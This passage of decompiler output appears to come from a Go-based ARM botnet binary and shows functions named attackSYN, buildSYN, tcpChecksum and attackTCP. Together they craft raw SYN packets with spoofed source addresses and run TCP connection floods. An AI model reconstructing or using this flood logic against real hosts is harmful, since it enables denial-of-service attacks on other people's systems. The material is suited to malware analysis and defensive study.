    local_24 = DAT_0026f118;
    local_20 = local_ac;
    local_ac = DAT_0026f134;
    local_a8 = (undefined4 *)0x1d;
    local_a4 = &local_2c;
    local_a0 = 2;
    local_9c = 2;
    FUN_0013c860();
    local_89 = 0;
    (*(code *)*local_4)();
    return;
  }
  local_ac = local_60;
  FUN_00088f7c(local_60,&stack0x0000000c,&local_a8);
  local_94 = in_stack_00000020;
  FUN_0026f934();
  return;
}


// ---- main.attackSYN.func1 @ 0026f138 ----

void main_attackSYN_func1(void)

{
  int iVar1;
  undefined4 uVar2;
  int *piVar3;
  char *pcVar5;
  char *pcVar7;
  int unaff_r7;
  int unaff_r10;
  char *pcStack_ac;
  char *pcStack_a8;
  int iStack_a4;
  int iStack_a0;
  undefined4 uStack_9c;
  undefined4 uStack_98;
  int iStack_94;
  int iStack_90;
  char cStack_84;
  char acStack_7d [10];
  char acStack_73 [6];
  undefined1 uStack_6d;
  char acStack_6c [16];
  int iStack_5c;
  undefined4 uStack_58;
  int iStack_54;
  int iStack_50;
  int iStack_4c;
  int iStack_48;
  char *pcStack_44;
  char *pcStack_40;
  undefined4 uStack_3c;
  char *pcStack_38;
  undefined4 uStack_30;
  undefined4 uStack_2c;
  undefined1 auStack_28 [20];
  char *pcStack_14;
  int iStack_10;
  char *pcStack_c;
  int iStack_8;
  undefined4 *puStack_4;
  int *piVar4;
  char *pcVar6;
  
  while (&uStack_30 <= *(undefined4 **)(unaff_r10 + 8)) {
    FUN_00086ccc();
  }
  uStack_2c = *(undefined4 *)(unaff_r7 + 4);
  pcStack_ac = *(char **)(unaff_r7 + 8);
  pcStack_a8 = *(char **)(unaff_r7 + 0xc);
  pcStack_38 = *(char **)(unaff_r7 + 0x24);
  iStack_4c = *(int *)(unaff_r7 + 0x28);
  iStack_48 = *(int *)(unaff_r7 + 0x2c);
  uStack_58 = *(undefined4 *)(unaff_r7 + 0x30);
  pcStack_44 = *(char **)(unaff_r7 + 0x34);
  pcStack_14 = *(char **)(unaff_r7 + 0x38);
  pcStack_c = *(char **)(unaff_r7 + 0x3c);
  uStack_30 = DAT_0026f42c;
  puStack_4 = &uStack_30;
  uStack_6d = 1;
  FUN_001a113c();
  piVar4 = &iStack_a4;
  pcVar6 = acStack_6c;
  do {
    piVar3 = (int *)((int)piVar4 + 1);
    *pcVar6 = (char)*piVar4;
    piVar4 = piVar3;
    pcVar6 = pcVar6 + 1;
  } while ((int)piVar3 <= (int)&uStack_98 + 3);
  pcVar6 = acStack_6c;
  pcVar7 = acStack_7d;
  do {
    pcVar5 = pcVar6 + 1;
    *pcVar7 = *pcVar6;
    pcVar6 = pcVar5;
    pcVar7 = pcVar7 + 1;
  } while ((int)pcVar5 <= (int)(acStack_6c + 0xf));
  if ((char)iStack_94 == '\0') {
    iStack_5c = 0;
    pcStack_40 = (char *)0x0;
  }
  else {
    iStack_5c = 0x10;
    pcStack_40 = acStack_7d;
  }
  if (iStack_5c != 4) {
    if (iStack_5c == 0x10) {
      for (iVar1 = 0; iVar1 < 10; iVar1 = iVar1 + 1) {
        if (pcStack_40[iVar1] != '\0') goto LAB_0026f3c4;
      }
      if ((pcStack_40[10] == -1) && (pcStack_40[0xb] == -1)) {
        pcStack_40 = pcStack_40 + 0xc;
        iStack_5c = 4;
        goto LAB_0026f24c;
      }
    }
LAB_0026f3c4:
    iStack_5c = 0;
    pcStack_40 = (char *)0x0;
  }
LAB_0026f24c:
  iStack_8 = unaff_r7 + 0x10;
  while( true ) {
    uVar2 = FUN_001254c0();
    uVar2 = FUN_00088f7c(uVar2,&pcStack_ac,auStack_28);
    uVar2 = FUN_00088f7c(uVar2,auStack_28,&pcStack_ac);
    FUN_00088f7c(uVar2,iStack_8,&uStack_98);
    FUN_00123744();
    if (cStack_84 == '\0') break;
    pcStack_ac = pcStack_38;
    pcStack_a8 = (char *)iStack_4c;
    iStack_a4 = iStack_48;
    iStack_a0 = CONCAT22(iStack_a0._2_2_,(short)uStack_58);
    FUN_0026f4e8();
    uStack_3c = uStack_9c;
    iStack_54 = uStack_98;
    iStack_50 = iStack_94;
    pcStack_ac = DAT_0026f430;
    FUN_0001e500();
    iStack_a4 = iStack_5c;
    if (3 < iStack_5c) {
      iStack_a4 = 4;
    }
    pcStack_ac = (char *)((int)pcStack_a8 + 4);
    pcVar6 = pcStack_a8;
    if (pcStack_40 != pcStack_ac) {
      iStack_10 = (int)pcStack_a8;
      pcStack_a8 = pcStack_40;
      FUN_00089030(iStack_a4,iStack_5c);
      pcVar6 = (char *)iStack_10;
    }
    pcStack_ac = pcStack_44;
    pcStack_a8 = (char *)uStack_3c;
    iStack_a4 = iStack_54;
    iStack_a0 = iStack_50;
    uStack_9c = 0;
    uStack_98 = DAT_0026f434;
    iStack_94 = (int)pcVar6;
    FUN_00118184();
    if (iStack_90 == 0) {
      pcStack_ac = pcStack_14;
      pcStack_a8 = (char *)0x1;
      iStack_a4 = 0;
      thunk_FUN_0001304c();
    }
    else {
      pcStack_ac = pcStack_c;
      pcStack_a8 = (char *)0x1;
      iStack_a4 = 0;
      thunk_FUN_0001304c();
    }
  }
  uStack_6d = 0;
  (*(code *)*puStack_4)();
  return;
}


// ---- main.attackSYN.func1.deferwrap1 @ 0026f438 ----

void FUN_0026f438(void)

{
  int *piVar1;
  int unaff_r7;
  int unaff_r10;
  undefined4 local_8;
  undefined4 local_4;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    FUN_00086ccc();
  }
  piVar1 = *(int **)(unaff_r10 + 0x10);
  if ((piVar1 != (int *)0x0) && (&stack0x00000004 == (undefined1 *)*piVar1)) {
    *piVar1 = (int)&local_8;
  }
  local_8 = *(undefined4 *)(unaff_r7 + 4);
  local_4 = 0xffffffff;
  FUN_00092ca4();
  return;
}


// ---- main.attackSYN.deferwrap1 @ 0026f494 ----

void FUN_0026f494(void)

{
  int *piVar1;
  int unaff_r7;
  int unaff_r10;
  undefined4 local_c [3];
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    FUN_00086ccc();
  }
  piVar1 = *(int **)(unaff_r10 + 0x10);
  if ((piVar1 != (int *)0x0) && (&stack0x00000004 == (undefined1 *)*piVar1)) {
    *piVar1 = (int)local_c;
  }
  local_c[0] = *(undefined4 *)(unaff_r7 + 4);
  FUN_001186f0();
  return;
}


// ---- main.buildSYN @ 0026f4e8 ----

void FUN_0026f4e8(void)

{
  undefined1 *puVar1;
  undefined4 uVar2;
  char cVar3;
  undefined1 *puVar4;
  int unaff_r10;
  undefined1 *in_stack_00000004;
  undefined4 in_stack_00000008;
  undefined4 in_stack_0000000c;
  undefined2 in_stack_00000010;
  undefined4 in_stack_00000014;
  undefined4 in_stack_00000018;
  undefined4 in_stack_0000001c;
  int local_50;
  undefined2 local_30;
  undefined1 local_2c [20];
  undefined1 local_18;
  char local_17;
  char local_16;
  char local_15;
  char local_14;
  undefined4 local_10;
  undefined1 *local_c;
  undefined4 local_8;
  undefined1 *local_4;
  undefined1 *puVar5;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    FUN_00086d30();
  }
  FUN_0014883c();
  local_c = (undefined1 *)local_50;
  FUN_0014883c();
  local_c = (undefined1 *)((int)local_c + 1);
  local_10._0_1_ = (char)local_50;
  cVar3 = (char)local_10;
  FUN_0014883c();
  local_14 = cVar3;
  FUN_0014883c();
  local_18 = SUB41(local_c,0);
  local_17 = (char)local_10;
  local_16 = local_14;
  local_15 = cVar3 + '\x01';
  FUN_0014883c();
  local_c = (undefined1 *)local_50;
  FUN_001487ec();
  uVar2 = in_stack_0000000c;
  puVar1 = in_stack_00000004;
  puVar5 = local_2c;
  do {
    puVar4 = puVar5 + 1;
    *puVar5 = 0;
    puVar5 = puVar4;
  } while ((int)puVar4 <= (int)(local_2c + 0x13));
  local_2c[0] = (undefined1)((uint)((int)local_c + 0x400) >> 8);
  local_2c[1] = (undefined1)((int)local_c + 0x400);
  local_2c[2] = (undefined1)((ushort)in_stack_00000010 >> 8);
  local_2c[3] = (undefined1)in_stack_00000010;
  local_2c[4] = 0;
  local_2c[5] = 0;
  local_2c[6] = 0xea;
  local_2c[7] = 0x60;
  local_2c[0xc] = 0x50;
  local_2c[0xd] = 2;
  local_2c[0xe] = 0x20;
  local_2c[0xf] = 0;
  FUN_0026f7dc();
  local_2c[0x10] = (undefined1)((ushort)local_30 >> 8);
  local_2c[0x11] = (undefined1)local_30;
  FUN_0006b348();
  local_4 = puVar1;
  *puVar1 = 0x45;
  puVar1[2] = 0;
  puVar1[3] = 0x28;
  FUN_0014883c();
  local_4[4] = 0;
  FUN_0014883c();
  local_4[5] = 0x14;
  local_4[6] = 0x40;
  local_4[7] = 0x40;
  local_4[8] = 6;
  if (&local_18 != local_4 + 0xc) {
    local_4[0xc] = local_18;
    local_4[0xd] = local_17;
    local_4[0xe] = local_16;
    local_4[0xf] = local_15;
  }
  if (in_stack_00000004 != local_4 + 0x10) {
    FUN_00089030();
  }
  FUN_0006b4b4();
  local_8 = uVar2;
  local_10 = 0x14;
  local_c = local_2c;
  FUN_00089030();
  return;
}


// ---- main.tcpChecksum @ 0026f7dc ----

void FUN_0026f7dc(undefined4 param_1)

{
  undefined1 *puVar1;
  byte bVar2;
  byte bVar3;
  uint uVar4;
  int iVar5;
  uint uVar6;
  uint extraout_r2;
  uint extraout_r2_00;
  uint extraout_r2_01;
  uint uVar7;
  uint extraout_r3;
  uint extraout_r3_00;
  uint unaff_r6;
  uint uVar8;
  int unaff_r10;
  undefined1 *puVar9;
  undefined4 unaff_lr;
  undefined1 uVar10;
  
  do {
    if (*(undefined1 **)(unaff_r10 + 8) < register0x00000054) {
      puVar9 = (undefined1 *)((int)register0x00000054 + -0xc);
      *(undefined4 *)((int)register0x00000054 + -0xc) = unaff_lr;
      uVar6 = *(uint *)((int)register0x00000054 + 0x14);
      uVar7 = *(uint *)((int)register0x00000054 + 8);
      iVar5 = 0;
      for (uVar4 = 0; (int)uVar4 < 4; uVar4 = uVar4 + 2) {
        uVar10 = uVar7 == uVar4;
        if (uVar7 <= uVar4) goto LAB_0026f91c;
        unaff_r6 = uVar4 + 1;
        uVar10 = uVar7 == unaff_r6;
        if (uVar7 <= unaff_r6) goto LAB_0026f910;
        puVar1 = (undefined1 *)(*(int *)((int)register0x00000054 + 4) + unaff_r6);
        uVar10 = uVar6 == uVar4;
        if (uVar6 <= uVar4) goto LAB_0026f908;
        uVar10 = uVar6 == unaff_r6;
        if (uVar6 <= unaff_r6) goto LAB_0026f8fc;
        unaff_r6 = (uint)CONCAT11(*(undefined1 *)(*(int *)((int)register0x00000054 + 0x10) + uVar4),
                                  *(undefined1 *)
                                   (*(int *)((int)register0x00000054 + 0x10) + unaff_r6));
        iVar5 = iVar5 + (uint)CONCAT11(*(undefined1 *)
                                        (*(int *)((int)register0x00000054 + 4) + uVar4),*puVar1) +
                unaff_r6;
      }
      uVar6 = *(uint *)((int)register0x00000054 + 0x20);
      uVar4 = iVar5 + uVar6 + 6;
      uVar7 = 0;
LAB_0026f88c:
      uVar10 = uVar6 == uVar7;
      if ((int)uVar6 <= (int)uVar7) {
        for (; 0xffff < uVar4; uVar4 = (uVar4 & 0xffff) + (uVar4 >> 0x10)) {
        }
        *(ushort *)((int)register0x00000054 + 0x28) = ~(ushort)uVar4;
        return;
      }
      if (uVar6 <= uVar7) goto LAB_0026f8f4;
      bVar2 = *(byte *)(*(int *)((int)register0x00000054 + 0x1c) + uVar7);
      unaff_r6 = uVar7 + 1;
      uVar8 = (uint)bVar2 << 8;
      uVar10 = uVar6 == unaff_r6;
      if ((int)uVar6 <= (int)unaff_r6) {
LAB_0026f884:
        uVar7 = uVar7 + 2;
        uVar4 = uVar4 + uVar8;
        goto LAB_0026f88c;
      }
      if (unaff_r6 < uVar6) {
        bVar3 = *(byte *)(*(int *)((int)register0x00000054 + 0x1c) + unaff_r6);
        unaff_r6 = (uint)bVar3;
        uVar8 = (uint)CONCAT11(bVar2,bVar3);
        goto LAB_0026f884;
      }
      uVar7 = FUN_00088870(unaff_r6,uVar6);
      uVar6 = extraout_r2;
LAB_0026f8f4:
      FUN_00088870(uVar7,uVar6);
      uVar6 = extraout_r2_00;
LAB_0026f8fc:
      uVar4 = FUN_00088870(unaff_r6,uVar6);
      uVar6 = extraout_r2_01;
LAB_0026f908:
      FUN_00088870(uVar4,uVar6);
      uVar7 = extraout_r3;
LAB_0026f910:
      uVar4 = FUN_00088870(unaff_r6,uVar7);
      uVar7 = extraout_r3_00;
LAB_0026f91c:
      param_1 = FUN_00088870(uVar4,uVar7);
      register0x00000054 = (BADSPACEBASE *)((int)register0x00000054 + -0xc);
      if ((bool)uVar10) {
        register0x00000054 = (BADSPACEBASE *)puVar9;
      }
    }
    unaff_lr = 0x26f930;
    param_1 = FUN_00086d30(param_1);
  } while( true );
}


// ---- main.attackTCP @ 0026f934 ----

void FUN_0026f934(void)

{
  int iVar1;
  int iVar2;
  undefined4 *puVar3;
  undefined4 *extraout_r3;
  undefined4 *unaff_r8;
  int unaff_r10;
  undefined4 unaff_lr;
  undefined4 in_stack_00000004;
  undefined4 in_stack_00000008;
  undefined4 in_stack_0000000c;
  int in_stack_00000024;
  undefined4 uVar4;
  undefined4 uVar5;
  undefined4 *puVar6;
  undefined4 *puVar7;
  undefined4 local_30;
  undefined4 local_2c;
  undefined4 local_1c [2];
  undefined4 local_14;
  undefined4 local_10;
  undefined4 *local_c;
  undefined4 *local_8;
  undefined4 local_4;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    unaff_lr = 0x26fac4;
    FUN_00086d30();
  }
  FUN_00088b90(0,local_1c);
  uVar4 = in_stack_00000008;
  FUN_0001b8f4();
  local_1c[0] = DAT_0026facc;
  FUN_0001b7c4();
  local_14 = DAT_0026fad0;
  uVar5 = 5;
  puVar7 = local_1c;
  local_10 = uVar4;
  FUN_0013c924();
  FUN_0001e500();
  local_4 = uVar5;
  for (iVar1 = in_stack_00000024; 0 < iVar1; iVar1 = iVar1 + -1) {
    puVar6 = (undefined4 *)0x1;
    FUN_00092ca4();
    uVar4 = DAT_0026fadc;
    FUN_0001e500();
    *puVar6 = DAT_0026fae0;
    puVar3 = puVar6 + 2;
    local_8 = puVar6;
    if (*DAT_0026fae4 != 0) {
      local_c = puVar6 + 2;
      iVar2 = FUN_00088810();
      *unaff_r8 = local_4;
      unaff_r8[1] = local_30;
      unaff_r8[2] = *(undefined4 *)(iVar2 + 0x1c);
      puVar7 = (undefined4 *)&stack0x00000010;
      uVar4 = DAT_0026fae8;
      puVar6 = extraout_r3;
      FUN_00024910();
      puVar3 = local_c;
    }
    local_8[1] = local_4;
    FUN_00088f7c(local_8,&stack0x00000010,puVar3,puVar3,unaff_lr,uVar4,puVar6,puVar7);
    local_8[8] = local_2c;
    local_8[7] = local_30;
    FUN_0005ca98();
  }
  FUN_00092e58();
  return;
}


// ---- main.attackTCP.func1 @ 0026faec ----

void main_attackTCP_func1(void)

{
  undefined4 uVar1;
  int unaff_r7;
  int unaff_r10;
  undefined4 uStack_64;
  undefined1 *puStack_60;
  undefined4 uStack_5c;
  undefined4 uStack_58;
  undefined4 uStack_54;
  undefined4 uStack_50;
  int iStack_4c;
  undefined4 uStack_48;
  int iStack_44;
  char cStack_3c;
  undefined1 uStack_35;
  undefined4 uStack_34;
  int iStack_30;
  undefined4 uStack_2c;
  undefined4 uStack_28;
  undefined1 auStack_24 [20];
  undefined4 uStack_10;
  undefined4 uStack_c;
  int iStack_8;
  undefined4 *puStack_4;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    FUN_00086ccc();
  }
  uStack_c = *(undefined4 *)(unaff_r7 + 4);
  uStack_2c = *(undefined4 *)(unaff_r7 + 0x1c);
  uStack_34 = *(undefined4 *)(unaff_r7 + 0x20);
  uStack_10 = DAT_0026fc68;
  puStack_4 = &uStack_10;
  uStack_35 = 1;
  iStack_8 = unaff_r7 + 8;
  while( true ) {
    uVar1 = FUN_001254c0();
    uVar1 = FUN_00088f7c(uVar1,&uStack_64,auStack_24);
    uVar1 = FUN_00088f7c(uVar1,auStack_24,&uStack_64);
    FUN_00088f7c(uVar1,iStack_8,&uStack_50);
    FUN_00123744();
    if (cStack_3c == '\0') break;
    uStack_64 = DAT_0026fc6c;
    puStack_60 = (undefined1 *)0x3;
    uStack_5c = uStack_2c;
    uStack_58 = uStack_34;
    uStack_54 = DAT_0026fc70;
    uStack_50 = 0;
    FUN_001947f4();
    if (iStack_44 == 0) {
      iStack_30 = iStack_4c;
      uStack_28 = uStack_48;
      uStack_64 = DAT_0026fc74;
      FUN_0001e500();
      *puStack_60 = 0xd;
      puStack_60[1] = 10;
      uStack_64 = uStack_28;
      uStack_5c = 2;
      uStack_58 = 2;
      (**(code **)(iStack_30 + 0x2c))();
      uStack_64 = uStack_28;
      (**(code **)(iStack_30 + 0x10))();
    }
  }
  uStack_35 = 0;
  (*(code *)*puStack_4)();
  return;
}


// ---- main.attackTCP.func1.deferwrap1 @ 0026fc78 ----

void FUN_0026fc78(void)

{
  int *piVar1;
  int unaff_r7;
  int unaff_r10;
  undefined4 local_8;
  undefined4 local_4;
  
  while (&stack0x00000000 <= *(undefined1 **)(unaff_r10 + 8)) {
    FUN_00086ccc();
  }
  piVar1 = *(int **)(unaff_r10 + 0x10);
  if ((piVar1 != (int *)0x0) && (&stack0x00000004 == (undefined1 *)*piVar1)) {
    *piVar1 = (int)&local_8;
  }
  local_8 = *(undefined4 *)(unaff_r7 + 4);
  local_4 = 0xffffffff;
  FUN_00092ca4();
  return;
}


